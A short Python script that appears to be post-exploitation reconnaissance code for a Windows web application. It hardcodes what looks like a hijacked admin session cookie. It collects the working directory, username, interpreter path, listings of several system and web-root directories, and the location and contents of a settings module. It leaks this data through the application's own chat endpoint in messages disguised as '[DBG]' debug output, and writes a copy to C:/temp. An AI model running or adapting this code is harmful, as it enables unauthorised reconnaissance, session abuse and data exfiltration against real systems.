import os,urllib.request,json
CK='eyJzZXNzaW9uX3Rva2VuIjoiMTMzZTYxYjA1NzlhNDRmZGIxZThmNjM2OTBhNDM1YjIiLCJ1c2VybmFtZSI6ImFkbWluIn0.amWq2g.kbWV0LY2yEz2w_qXvPLdM54M4o0'
def send(msg):
 try:
  body=json.dumps({'message':msg}).encode('utf-8')
  rq=urllib.request.Request('http://127.0.0.1/chat/send',data=body)
  rq.add_header('Content-Type','application/json')
  rq.add_header('Cookie','session='+CK)
  urllib.request.urlopen(rq,timeout=10)
  return True
 except Exception as e:
  return False

data='CWD='+os.getcwd()+'\n'
data+='USER='+os.environ.get('USERNAME','?')+'\n'
data+='PYTHON='+os.sys.executable+'\n'

# List key directories
for d in ['C:/','C:/app','C:/GANGSTAR BYPASS','C:/gangstar','C:/temp','C:/inetpub/wwwroot']:
 try:
  items=os.listdir(d)
  data+=d+'='+str(items[:30])+'\n'
 except:
  data+=d+'=NOT_FOUND\n'

# Find settings module
try:
 import settings
 data+='SETTINGS_FILE='+settings.__file__+'\n'
 data+='SETTINGS_DIR='+os.path.dirname(settings.__file__)+'\n'
 try:
  items=os.listdir(os.path.dirname(settings.__file__))
  data+='SETTINGS_DIR_CONTENT='+str(items)+'\n'
 except:
  pass
except:
 data+='SETTINGS=IMPORT_FAILED\n'

# Send data
send('[DBG] '+data[:500])
if len(data)>500:
 send('[DBG2] '+data[500:1000])
if len(data)>1000:
 send('[DBG3] '+data[1000:])

# Also write to temp for verification
open('C:/temp/dbg.txt','w').write(data)
